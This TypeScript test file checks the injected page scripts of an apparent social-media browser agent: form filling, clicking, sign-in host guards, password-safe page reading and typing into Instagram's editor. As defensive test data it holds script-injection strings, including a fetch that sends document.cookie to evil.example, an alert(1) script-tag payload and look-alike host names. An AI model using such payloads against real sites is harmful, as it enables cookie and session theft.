import { runInNewContext } from 'node:vm'
import { describe, expect, it } from 'vitest'
import { clickScript, describeFailure, existsScript, fileInputByRefScript, fileInputScript, fillScript, locateScript, mouseSeenScript, mouseWatchScript, pageReadingScript, prepareTypingScript, scriptClickScript, selectOptionScript, setValueScript, signInScript, typedScript, typingGuardScript, type PageReading } from './page-scripts'

// A tiny DOM: enough to run the injected scripts and observe what they do.
class FakeEvent {
  constructor(
    readonly type: string,
    readonly init: Record<string, unknown> = {}
  ) {}
}
class FakeInputEvent extends FakeEvent {}
class FakeMouseEvent extends FakeEvent {}

class FakeInput {
  tagName = 'INPUT'
  disabled = false
  readOnly = false
  type = 'text'
  isContentEditable = false
  focused = false
  events: string[] = []
  nativeSetterCalls = 0
  private stored = ''
  rejectValue = false
  scrollIntoView(): void {}
  focus(): void {
    this.focused = true
  }
  dispatchEvent(e: FakeEvent): void {
    this.events.push(e.type)
  }
  getAttribute(): string | null {
    return null
  }
  click(): void {
    this.events.push('click')
  }
  get value(): string {
    return this.stored
  }
  /** Not assignable directly in the script: only through the prototype setter. */
  setNative(v: string): void {
    this.nativeSetterCalls += 1
    if (!this.rejectValue) this.stored = v
  }
}
// The script reads the setter from HTMLInputElement.prototype / HTMLTextAreaElement.prototype.
class HTMLInputElement {}
class HTMLTextAreaElement {}
for (const proto of [HTMLInputElement.prototype, HTMLTextAreaElement.prototype]) {
  Object.defineProperty(proto, 'value', {
    set(this: FakeInput, v: string) {
      this.setNative(v)
    },
    get(this: FakeInput) {
      return this.value
    }
  })
}

interface FakeRoot {
  querySelector(selector: string): unknown
  querySelectorAll(selector: string): unknown[]
}

function makeRoot(table: Record<string, unknown>, hosts: { shadowRoot: FakeRoot }[] = []): FakeRoot {
  return {
    querySelector: (selector) => table[selector] ?? null,
    querySelectorAll: () => hosts
  }
}

function run<T>(script: string, document: unknown, extra: Record<string, unknown> = {}): T {
  return runInNewContext(script, {
    document,
    HTMLInputElement,
    HTMLTextAreaElement,
    InputEvent: FakeInputEvent,
    MouseEvent: FakeMouseEvent,
    Event: FakeEvent,
    window: {},
    ...extra
  }) as T
}

describe('fillScript', () => {
  it('focuses, uses the native value setter, then fires input and change', () => {
    const input = new FakeInput()
    const result = run<{ ok: boolean }>(fillScript('textarea[name="text"]', 'Hello "world"\nsecond line'), makeRoot({ 'textarea[name="text"]': input }))
    expect(result).toEqual({ ok: true })
    expect(input.focused).toBe(true)
    expect(input.value).toBe('Hello "world"\nsecond line')
    expect(input.nativeSetterCalls).toBe(1)
    expect(input.events).toEqual(['input', 'change'])
  })

  it('reports a missing element, a disabled element and a rejected value instead of pretending success', () => {
    expect(run(fillScript('#nope', 'x'), makeRoot({}))).toEqual({ ok: false, reason: 'not_found' })
    const disabled = Object.assign(new FakeInput(), { disabled: true })
    expect(run(fillScript('#a', 'x'), makeRoot({ '#a': disabled }))).toEqual({ ok: false, reason: 'disabled' })
    const rejecting = Object.assign(new FakeInput(), { rejectValue: true })
    expect(run(fillScript('#b', 'x'), makeRoot({ '#b': rejecting }))).toEqual({ ok: false, reason: 'value_rejected' })
  })

  it('treats text and selector as data: quotes and code in them cannot break out of the script', () => {
    const hostile = `"); globalThis.pwned = true; ("`
    const input = new FakeInput()
    const sandbox: Record<string, unknown> = {}
    const result = run<{ ok: boolean }>(fillScript(hostile, hostile), makeRoot({ [hostile]: input }), sandbox)
    expect(result.ok).toBe(true)
    expect(input.value).toBe(hostile)
    expect(sandbox.pwned).toBeUndefined()
  })

  it('finds controls inside open shadow roots', () => {
    const input = new FakeInput()
    const shadow = makeRoot({ 'textarea[name="title"]': input })
    const document = makeRoot({}, [{ shadowRoot: shadow }])
    expect(run(fillScript('textarea[name="title"]', 'T'), document)).toEqual({ ok: true })
    expect(input.value).toBe('T')
  })
})

describe('clickScript', () => {
  it('dispatches the pointer sequence and then clicks', () => {
    const button = new FakeInput()
    expect(run(clickScript('button.save'), makeRoot({ 'button.save': button }))).toEqual({ ok: true })
    expect(button.events).toEqual(['pointerdown', 'mousedown', 'pointerup', 'mouseup', 'click'])
  })

  it('does not click a disabled or missing element', () => {
    const button = Object.assign(new FakeInput(), { disabled: true })
    expect(run(clickScript('b'), makeRoot({ b: button }))).toEqual({ ok: false, reason: 'disabled' })
    expect(button.events).toEqual([])
    expect(run(clickScript('c'), makeRoot({}))).toEqual({ ok: false, reason: 'not_found' })
  })
})

describe('existence and file input probes', () => {
  it('reports whether a selector matches, through shadow roots as well', () => {
    expect(run(existsScript('#a'), makeRoot({ '#a': {} }))).toBe(true)
    expect(run(existsScript('#a'), makeRoot({}))).toBe(false)
    expect(run(existsScript('#a'), makeRoot({}, [{ shadowRoot: makeRoot({ '#a': {} }) }]))).toBe(true)
  })

  it('returns the element only when it is a file input', () => {
    const file = Object.assign(new FakeInput(), { type: 'file' })
    expect(run(fileInputScript('input[type="file"]'), makeRoot({ 'input[type="file"]': file }))).toBe(file)
    expect(run(fileInputScript('input'), makeRoot({ input: new FakeInput() }))).toBeNull()
  })

  it('finds a file input by the label of the snapshot, and nothing else gets in as a selector', () => {
    const file = Object.assign(new FakeInput(), { type: 'file' })
    expect(run(fileInputByRefScript('e4'), makeRoot({ '[data-ppd-ref="e4"]': file }))).toBe(file)
    expect(run(fileInputByRefScript('e4'), makeRoot({ '[data-ppd-ref="e4"]': new FakeInput() }))).toBeNull()
    expect(() => fileInputByRefScript('e4"],body[x="')).toThrow('Not an element label')
  })
})

describe('failure descriptions', () => {
  it('names the action, the selector and the reason', () => {
    expect(describeFailure('fill', '#x', { ok: false, reason: 'not_found' }).message).toBe('Could not fill "#x": the element was not found.')
    expect(describeFailure('click', '#y', null).message).toMatch(/returned no result/)
  })
})

describe('signInScript (DEC-014)', () => {
  const form = { username: 'natal_bot', password: 'S3cret-Pa$$w0rd!', hosts: ['reddit.com'] }

  it('is valid JavaScript for any password, even one made to break out of a string', () => {
    for (const password of ['a"b', "a'b", 'a`${x}`b', 'a\\b', 'a</script><script>alert(1)</script>', 'line\u2028sep', 'p'.repeat(256)]) {
      expect(() => new Function(`return ${signInScript({ ...form, password })}`)).not.toThrow()
    }
  })

  it('checks where it is before it touches any field', () => {
    const script = signInScript(form)
    const guard = script.indexOf("status: 'wrong_host'")
    expect(guard).toBeGreaterThan(-1)
    for (const touch of ['set(user', 'set(pass', '.click()', 'requestSubmit']) expect(script.indexOf(touch)).toBeGreaterThan(guard)
    expect(script).toContain("location.protocol !== 'https:'")
    expect(script).toContain('window.top !== window')
  })

  it('answers with a status only, never with a value', () => {
    const answers = [...signInScript(form).matchAll(/return \{ ([^}]*) \}/g)].map((m) => m[1])
    expect(answers.length).toBeGreaterThan(0)
    for (const answer of answers) expect(answer).toMatch(/^status: /)
  })

  it('waits for React/SPA buttons to clear aria-disabled before clicking and resets _valueTracker', () => {
    const script = signInScript(form)
    expect(script).toContain('_valueTracker')
    expect(script).toContain("getAttribute('aria-disabled') !== 'true'")
  })
})

describe('pageReadingScript: what a person can read, never what they typed', () => {
  interface Node {
    innerText: string
    value?: string
    rect: { width: number; height: number }
    style?: Record<string, string>
  }
  const read = (nodes: Node[], body: string, title = 'Facebook'): PageReading => {
    const element = (n: Node) => ({
      innerText: n.innerText,
      value: n.value,
      shadowRoot: null,
      parentElement: null,
      nodeType: 1,
      style: n.style ?? {},
      getBoundingClientRect: () => n.rect
    })
    const els = nodes.map(element)
    const document = {
      title,
      body: { innerText: body },
      querySelectorAll: (selector: string) => (selector === '*' ? [] : els)
    }
    const getComputedStyle = (el: { style: Record<string, string> }) => ({ display: 'block', visibility: 'visible', opacity: '1', ...el.style })
    return runInNewContext(pageReadingScript(), { document, getComputedStyle }) as PageReading
  }
  const box = { width: 300, height: 40 }

  it('returns the title, the start of the text and the visible messages', () => {
    const out = read([{ innerText: 'We could   not create\nyour account', rect: box }], 'Get started on Facebook', '  Facebook  ')
    expect(out).toEqual({ title: 'Facebook', text: 'Get started on Facebook', alerts: ['We could not create your account'] })
  })

  it('leaves out messages nobody can see, very short ones and repeats', () => {
    const out = read(
      [
        { innerText: 'Hidden error', rect: { width: 0, height: 0 } },
        { innerText: 'Gone', rect: box, style: { display: 'none' } },
        { innerText: 'ok', rect: box },
        { innerText: 'Invalid e-mail address', rect: box },
        { innerText: 'Invalid e-mail address', rect: box }
      ],
      'body'
    )
    expect(out.alerts).toEqual(['Invalid e-mail address'])
  })

  it('never reads the value of a field: a typed password is not in the result', () => {
    const out = read([{ innerText: 'Check the form', value: 'hunter2-secret', rect: box }], 'Name Password')
    expect(JSON.stringify(out)).not.toContain('hunter2')
    expect(pageReadingScript()).not.toMatch(/\.value\b/)
  })

  it('cuts a long page and a long message', () => {
    const out = read([{ innerText: 'm'.repeat(500), rect: box }], 'x'.repeat(5000))
    expect(out.text).toHaveLength(1500)
    expect(out.alerts[0]).toHaveLength(200)
  })
})

describe('step scripts of the browser agent (DEC-017)', () => {
  it('only ever look for an element by a label, never by a selector the engine could write', () => {
    for (const make of [locateScript, prepareTypingScript, scriptClickScript]) {
      expect(() => make('e12')).not.toThrow()
      expect(() => make('input[name=x]')).toThrow(/Not an element label/)
      expect(() => make('e1"]);alert(1);//')).toThrow(/Not an element label/)
    }
    expect(() => typedScript('e1; x', 'a')).toThrow(/Not an element label/)
    expect(() => setValueScript('', 'a')).toThrow(/Not an element label/)
    expect(() => selectOptionScript('../e1', 'a')).toThrow(/Not an element label/)
  })

  it('are valid scripts, and carry the text as a string literal that cannot break out', () => {
    const hostile = '"); fetch("https://evil.example/?"+document.cookie); ("'
    for (const script of [locateScript('e1'), prepareTypingScript('e1'), typedScript('e1', hostile), setValueScript('e1', hostile), selectOptionScript('e1', hostile), scriptClickScript('e1')]) {
      expect(() => new Function(`return ${script}`)).not.toThrow()
    }
    expect(setValueScript('e1', hostile)).toContain(JSON.stringify(hostile))
  })

  it('judge what is under the click point through the shadow roots: a footer in the same dialog that covers the element is not a hit', () => {
    // A dialog drawn in a shadow root: from the page the point answers with the dialog's host; inside it, the footer lies over the list's last rows.
    // A loose stand-in for DOM nodes: the script only reads the few fields set here.
    type Stub = Record<string, unknown>
    const node = (name: string, parent: unknown = null, extra: Stub = {}): Stub => ({ name, parentNode: parent, getRootNode: () => ({}), ...extra })
    const host = node('modal')
    const shadow: Stub = { host, parentNode: null, getRootNode: () => shadow, querySelector: () => null, querySelectorAll: () => [] }
    host.shadowRoot = shadow
    const list = node('list', shadow)
    const radio = node('radio', list, { tagName: 'FACEPLATE-RADIO-INPUT', disabled: false, getBoundingClientRect: () => ({ left: 100, top: 300, width: 300, height: 40 }), getRootNode: () => shadow, contains: () => false })
    const footer = node('footer', shadow)
    const label = node('label', shadow)
    radio.parentNode = label
    label.parentNode = list
    const run = (under: Record<string, unknown> | null): { hit: boolean; inView: boolean } => {
      shadow.elementFromPoint = () => under
      const document = { querySelector: () => radio, querySelectorAll: () => [], elementFromPoint: () => host }
      return runInNewContext(locateScript('e5'), { document, window: { innerWidth: 1280, innerHeight: 418 } }) as { hit: boolean; inView: boolean }
    }
    expect(run(footer).hit).toBe(false) // the footer is on top of the radio's point
    expect(run(radio).hit).toBe(true) // the radio itself
    expect(run(label).hit).toBe(true) // the label that wraps it takes the click for it
    expect(run(null).hit).toBe(true) // a closed shadow root cannot be looked into: its host stands for what is inside it, which holds the radio
    expect(run(footer).inView).toBe(true)
  })

  it('count the real mouse presses a page receives, and ignore the ones a script makes', () => {
    const listeners: ((e: { isTrusted: boolean }) => void)[] = []
    const window: Record<string, unknown> = { addEventListener: (_type: string, fn: (e: { isTrusted: boolean }) => void) => listeners.push(fn) }
    const run = (script: string): { ok: boolean } => runInNewContext(script, { window }) as { ok: boolean }
    expect(run(mouseWatchScript())).toEqual({ ok: true })
    expect(run(mouseSeenScript())).toEqual({ ok: false })
    listeners[0]({ isTrusted: false })
    expect(run(mouseSeenScript())).toEqual({ ok: false })
    listeners[0]({ isTrusted: true })
    expect(run(mouseSeenScript())).toEqual({ ok: true })
    run(mouseWatchScript()) // watching again starts from zero and does not add a second listener
    expect(listeners).toHaveLength(1)
    expect(run(mouseSeenScript())).toEqual({ ok: false })
  })

  it('select a native option by whole text first, then by start, and report why when they cannot', () => {
    class Option {
      constructor(readonly textContent: string, readonly value: string) {}
    }
    class HTMLSelectElement {
      disabled = false
      value = ''
      events: string[] = []
      options = [new Option('January', '1'), new Option('March', '3'), new Option('May', '5'), new Option('Marchland', '9')]
      focus(): void {}
      dispatchEvent(e: FakeEvent): void {
        this.events.push(e.type)
      }
    }
    const run = (script: string, el: unknown): Record<string, unknown> =>
      runInNewContext(script, { document: { querySelector: () => el, querySelectorAll: () => [el], getElementById: () => null }, HTMLSelectElement, Event: FakeEvent }) as Record<string, unknown>
    const list = new HTMLSelectElement()
    ;(list as unknown as { shadowRoot: null }).shadowRoot = null
    expect(run(selectOptionScript('e4', 'march'), list)).toEqual({ ok: true })
    expect(list.value).toBe('3')
    expect(list.events).toEqual(['input', 'change'])
    expect(run(selectOptionScript('e4', 'Ma'), new HTMLSelectElement())).toEqual({ ok: true })
    expect(run(selectOptionScript('e4', 'Smarch'), new HTMLSelectElement())).toEqual({ ok: false, reason: 'no_such_option' })
    expect(run(selectOptionScript('e4', 'x'), { shadowRoot: null })).toEqual({ ok: false, reason: 'not_a_list' })
  })
})

describe('typingGuardScript (asked right before text is typed)', () => {
  const REF = '[data-ppd-ref="e1"]'
  /** Runs the guard on a page at `host` whose focus is whatever `focus` returns for the element. */
  function guard(hosts: string[], host: string, focus: (el: FakeInput) => unknown = (el) => el): { ok: boolean; reason?: string; host?: string } {
    const el = new FakeInput()
    const document = { ...makeRoot({ [REF]: el }), activeElement: focus(el) }
    return run(typingGuardScript('e1', hosts), document, { location: { hostname: host } })
  }

  it('passes only on a host of the platform with the cursor in the element', () => {
    expect(guard(['instagram.com'], 'www.instagram.com')).toEqual({ ok: true })
    expect(guard(['instagram.com'], 'INSTAGRAM.com')).toEqual({ ok: true })
    expect(guard(['facebook.com', 'instagram.com'], 'm.instagram.com')).toEqual({ ok: true })
  })

  it('refuses any other host, a look-alike, and a host that only ends with the same letters, and names the host', () => {
    for (const host of ['threads.net', 'instagram.com.evil.example', 'notinstagram.com', 'evilinstagram.com', '', 'instagram.co']) {
      expect(guard(['instagram.com'], host), host).toEqual({ ok: false, reason: 'wrong_host', host })
    }
    expect(guard([], 'instagram.com')).toMatchObject({ ok: false, reason: 'wrong_host' })
  })

  it('refuses when the cursor is in another element, or nowhere', () => {
    expect(guard(['instagram.com'], 'instagram.com', () => new FakeInput())).toEqual({ ok: false, reason: 'not_focused' })
    expect(guard(['instagram.com'], 'instagram.com', () => null)).toEqual({ ok: false, reason: 'not_focused' })
    expect(guard(['instagram.com'], 'instagram.com', () => ({}))).toEqual({ ok: false, reason: 'not_focused' })
  })

  it('follows the cursor into an open shadow root, and into nested ones', () => {
    expect(guard(['instagram.com'], 'instagram.com', (el) => ({ shadowRoot: { activeElement: el } }))).toEqual({ ok: true })
    expect(guard(['instagram.com'], 'instagram.com', (el) => ({ shadowRoot: { activeElement: { shadowRoot: { activeElement: el } } } }))).toEqual({ ok: true })
    expect(guard(['instagram.com'], 'instagram.com', () => ({ shadowRoot: { activeElement: new FakeInput() } }))).toEqual({ ok: false, reason: 'not_focused' })
  })

  it('says the element is gone when it is not in the page, whatever the host', () => {
    const result = run<{ ok: boolean; reason?: string }>(typingGuardScript('e9', ['instagram.com']), { ...makeRoot({}), activeElement: null }, { location: { hostname: 'instagram.com' } })
    expect(result).toEqual({ ok: false, reason: 'not_found' })
  })

  it('treats the hosts as data: quotes and code in them cannot break out of the script', () => {
    const sandbox: Record<string, unknown> = {}
    const hostile = `x"]; globalThis.pwned = true; ["`
    expect(guard([hostile], 'instagram.com').ok).toBe(false)
    run(typingGuardScript('e1', [hostile]), { ...makeRoot({ [REF]: new FakeInput() }), activeElement: null }, { location: { hostname: 'a.b' }, globalThis: sandbox })
    expect(sandbox.pwned).toBeUndefined()
  })
})

describe('Lexical and rich contenteditable typing scripts', () => {
  const REF = '[data-ppd-ref="e7"]'

  function makeLexicalEnv(opts: { acceptPaste?: boolean; acceptBeforeInput?: boolean; lexical?: boolean; dialogText?: string } = {}) {
    const lexical = opts.lexical ?? true
    let text = ''
    let hasLexicalText = false
    let rawTextContentWrites = 0
    let dialogText = opts.dialogText ?? ''
    const events: string[] = []
    const pNode = { tagName: 'P' }
    const rangeOps: string[] = []
    const dialogNode = {
      get innerText() {
        return dialogText
      }
    }
    const el: Record<string, unknown> = {
      tagName: 'DIV',
      isContentEditable: true,
      disabled: false,
      readOnly: false,
      shadowRoot: null,
      get innerText() {
        return text
      },
      get textContent() {
        return text.replace(/\n+/g, '')
      },
      set textContent(v: string) {
        rawTextContentWrites += 1
        text = v
      },
      getAttribute: (name: string) => (name === 'role' ? 'textbox' : name === 'contenteditable' ? 'true' : null),
      hasAttribute: (name: string) => lexical && name === 'data-lexical-editor',
      closest: (sel: string) => (sel.includes('dialog') && dialogText ? dialogNode : null),
      querySelector: (sel: string) => {
        if (sel.includes('data-lexical-text')) return hasLexicalText ? { tagName: 'SPAN' } : null
        if (sel.includes('p')) return pNode
        return null
      },
      scrollIntoView: () => undefined,
      click: () => events.push('click'),
      focus: () => events.push('focus'),
      dispatchEvent: (e: { type: string; clipboardData?: { getData: (t: string) => string }; inputType?: string; data?: string }) => {
        events.push(e.type)
        if (e.type === 'paste' && opts.acceptPaste) {
          const pasted = e.clipboardData?.getData('text/plain') ?? ''
          setTimeout(() => {
            text = pasted
            hasLexicalText = true
            if (dialogText.includes('0/2,200')) dialogText = dialogText.replace('0/2,200', `${pasted.length}/2,200`)
          }, 5)
        }
        if (e.type === 'beforeinput' && e.inputType === 'insertText' && opts.acceptBeforeInput) {
          const inserted = e.data ?? ''
          setTimeout(() => {
            text = inserted
            hasLexicalText = true
            if (dialogText.includes('0/2,200')) dialogText = dialogText.replace('0/2,200', `${inserted.length}/2,200`)
          }, 5)
        }
        return true
      }
    }
    const document = {
      ...makeRoot({ [REF]: el }),
      createRange: () => ({
        selectNodeContents: () => rangeOps.push('selectNodeContents'),
        setStart: (target: unknown, offset: number) => rangeOps.push(`setStart:${target === pNode ? 'p' : 'el'}:${offset}`),
        collapse: (toStart: boolean) => rangeOps.push(`collapse:${String(toStart)}`)
      }),
      dispatchEvent: (e: { type: string }) => events.push(`doc:${e.type}`)
    }
    const window = {
      getSelection: () => ({ removeAllRanges: () => undefined, addRange: () => undefined })
    }
    class FakeDataTransfer {
      private readonly map = new Map<string, string>()
      setData(k: string, v: string): void {
        this.map.set(k, v)
      }
      getData(k: string): string {
        return this.map.get(k) ?? ''
      }
    }
    class FakeClipboardEvent {
      readonly clipboardData?: FakeDataTransfer
      constructor(readonly type: string, init?: { clipboardData?: FakeDataTransfer }) {
        this.clipboardData = init?.clipboardData
      }
    }
    class FakeInputEvent {
      readonly inputType?: string
      readonly data?: string
      constructor(readonly type: string, init?: { inputType?: string; data?: string }) {
        this.inputType = init?.inputType
        this.data = init?.data
      }
    }
    class FakeMouseEvent {
      constructor(readonly type: string) {}
    }
    const ctx = {
      document,
      window,
      Event: FakeEvent,
      MouseEvent: FakeMouseEvent,
      InputEvent: FakeInputEvent,
      ClipboardEvent: FakeClipboardEvent,
      DataTransfer: FakeDataTransfer,
      setTimeout
    }
    return {
      el,
      ctx,
      events,
      rangeOps,
      setState: (t: string, reconciled: boolean) => {
        text = t
        hasLexicalText = reconciled
      },
      get rawTextContentWrites() {
        return rawTextContentWrites
      }
    }
  }

  it('activates an empty Lexical editor with click/focus and a collapsed caret inside <p>', async () => {
    const env = makeLexicalEnv()
    const res = await (runInNewContext(prepareTypingScript('e7'), env.ctx) as Promise<{ ok: boolean }>)
    expect(res).toEqual({ ok: true })
    expect(env.events).toContain('mousedown')
    expect(env.events).toContain('click')
    expect(env.events).toContain('focus')
    expect(env.events).toContain('doc:selectionchange')
    expect(env.rangeOps).toEqual(['setStart:p:0', 'collapse:true'])
  })

  it('typedScript accepts normalized multi-line text only when Lexical actually reconciled [data-lexical-text="true"]', () => {
    const env = makeLexicalEnv()
    env.setState('Line 1\n\nLine 2\u200b', true)
    expect(runInNewContext(typedScript('e7', 'Line 1\n\nLine 2'), env.ctx)).toEqual({ ok: true })

    // Raw DOM text without [data-lexical-text="true"] must NOT pass on a Lexical editor.
    env.setState('Line 1\n\nLine 2', false)
    expect(runInNewContext(typedScript('e7', 'Line 1\n\nLine 2'), env.ctx)).toEqual({ ok: false })
  })

  it('setValueScript pastes into Lexical asynchronously and verifies reconciliation without ever writing textContent', async () => {
    const env = makeLexicalEnv({ acceptPaste: true })
    const res = await (runInNewContext(setValueScript('e7', 'Every year I forget how early it gets dark in Chicago.'), env.ctx) as Promise<{ ok: boolean }>)
    expect(res).toEqual({ ok: true })
    expect(env.events).toContain('paste')
    expect(env.rawTextContentWrites).toBe(0)
  })

  it('setValueScript refuses instead of clobbering textContent when a Lexical editor rejects paste and beforeinput', async () => {
    const env = makeLexicalEnv({ acceptPaste: false, acceptBeforeInput: false })
    const res = await (runInNewContext(setValueScript('e7', 'Caption text'), env.ctx) as Promise<{ ok: boolean; reason?: string }>)
    expect(res.ok).toBe(false)
    expect(res.reason).toMatch(/^rich_editor_rejected:div role=textbox/)
    expect(env.rawTextContentWrites).toBe(0)
  })

  it('refuses to confirm typing when an Instagram dialog caption counter stays at 0/2,200, and passes once the counter updates', async () => {
    // Non-Lexical contenteditable inside an Instagram dialog where DOM text appeared but React state stayed at 0/2,200.
    const stuck = makeLexicalEnv({ lexical: false, acceptPaste: false, dialogText: 'Create new post\n0/2,200\nShare' })
    stuck.setState('Caption text', false)
    expect(runInNewContext(typedScript('e7', 'Caption text'), stuck.ctx)).toEqual({ ok: false })
    const refused = await (runInNewContext(setValueScript('e7', 'Caption text'), stuck.ctx) as Promise<{ ok: boolean; reason?: string }>)
    expect(refused.ok).toBe(false)
    expect(refused.reason).toMatch(/^caption_counter_zero:/)

    // When paste updates Instagram's counter from 0/2,200 to 12/2,200, setValueScript succeeds.
    const working = makeLexicalEnv({ lexical: true, acceptPaste: true, dialogText: 'Create new post\n0/2,200\nShare' })
    const ok = await (runInNewContext(setValueScript('e7', 'Caption text'), working.ctx) as Promise<{ ok: boolean }>)
    expect(ok).toEqual({ ok: true })

    // Even when Instagram omits role="dialog" on the modal wrapper (closest returns null), body text 0/2,200 is still caught.
    const noRoleDialog = makeLexicalEnv({ lexical: false, acceptPaste: false, dialogText: '' })
    ;(noRoleDialog.ctx.document as unknown as { body: { innerText: string } }).body = { innerText: 'Create new post Add a caption... 0/2,200 Share' }
    noRoleDialog.setState('Caption text', false)
    expect(runInNewContext(typedScript('e7', 'Caption text'), noRoleDialog.ctx)).toEqual({ ok: false })

    // Even when el.closest('[role="dialog"]') matches a smaller inner dialog without 0/2,200, document.body's 0/2,200 is still caught.
    const nestedDialog = makeLexicalEnv({ lexical: false, acceptPaste: false, dialogText: 'Inner wrapper without counter' })
    ;(nestedDialog.ctx.document as unknown as { body: { innerText: string } }).body = { innerText: 'Create new post Add a caption... 0/2,200 Share' }
    nestedDialog.setState('Caption text', false)
    expect(runInNewContext(typedScript('e7', 'Caption text'), nestedDialog.ctx)).toEqual({ ok: false })
  })
})
